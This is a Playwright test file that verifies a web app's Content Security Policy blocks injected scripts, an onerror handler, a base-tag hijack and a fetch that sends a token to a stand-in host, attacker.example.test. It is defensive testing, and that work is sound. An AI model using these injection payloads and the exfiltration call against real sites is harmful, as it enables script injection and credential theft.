import { expect, test } from '@playwright/test'
import { mockGoogle } from './fixtures/google'
import { connect } from './fixtures/importMailbox'

// Runs against the production build only. Development pages carry no policy.
test('the built page blocks injected scripts and data exfiltration', async ({
  page,
}) => {
  const leaked: string[] = []
  await page.route('https://attacker.example.test/**', (route) => {
    leaked.push(route.request().url())
    return route.fulfill({ body: 'window.pwned = true' })
  })
  await page.goto('/app')
  await expect(page.locator('.app-shell')).toBeVisible()
  const result = await page.evaluate(async () => {
    const violations: string[] = []
    document.addEventListener('securitypolicyviolation', (event) =>
      violations.push(event.effectiveDirective),
    )
    const inline = document.createElement('script')
    inline.textContent = 'window.pwned = true'
    const remote = document.createElement('script')
    remote.src = 'https://attacker.example.test/x.js'
    const image = document.createElement('img')
    image.setAttribute('onerror', 'window.pwned = true')
    image.src = 'data:broken'
    const base = document.createElement('base')
    base.href = 'https://attacker.example.test/'
    document.body.append(inline, remote, image, base)
    const sent = await fetch('https://attacker.example.test/?token=x').then(
      () => true,
      () => false,
    )
    await new Promise((resolve) => setTimeout(resolve, 300))
    return {
      sent,
      violations: [...new Set(violations)],
      pwned: 'pwned' in window,
      base: document.baseURI,
    }
  })
  expect(result.sent).toBe(false)
  expect(result.pwned).toBe(false)
  expect(result.base).not.toContain('attacker')
  expect(result.violations).toEqual(
    expect.arrayContaining(['connect-src', 'script-src-elem', 'base-uri']),
  )
  expect(leaked).toEqual([])
})

test('normal use causes no policy violation', async ({ page }) => {
  const problems: string[] = []
  page.on('console', (message) => {
    if (/Content Security Policy/i.test(message.text()))
      problems.push(message.text())
  })
  await mockGoogle(page)
  await page.goto('/')
  await page.goto('/app')
  await connect(page)
  await page.locator('.mail-row').first().click()
  await expect(page.getByText(/Synthetic full-message body/)).toBeVisible()
  expect(problems).toEqual([])
})
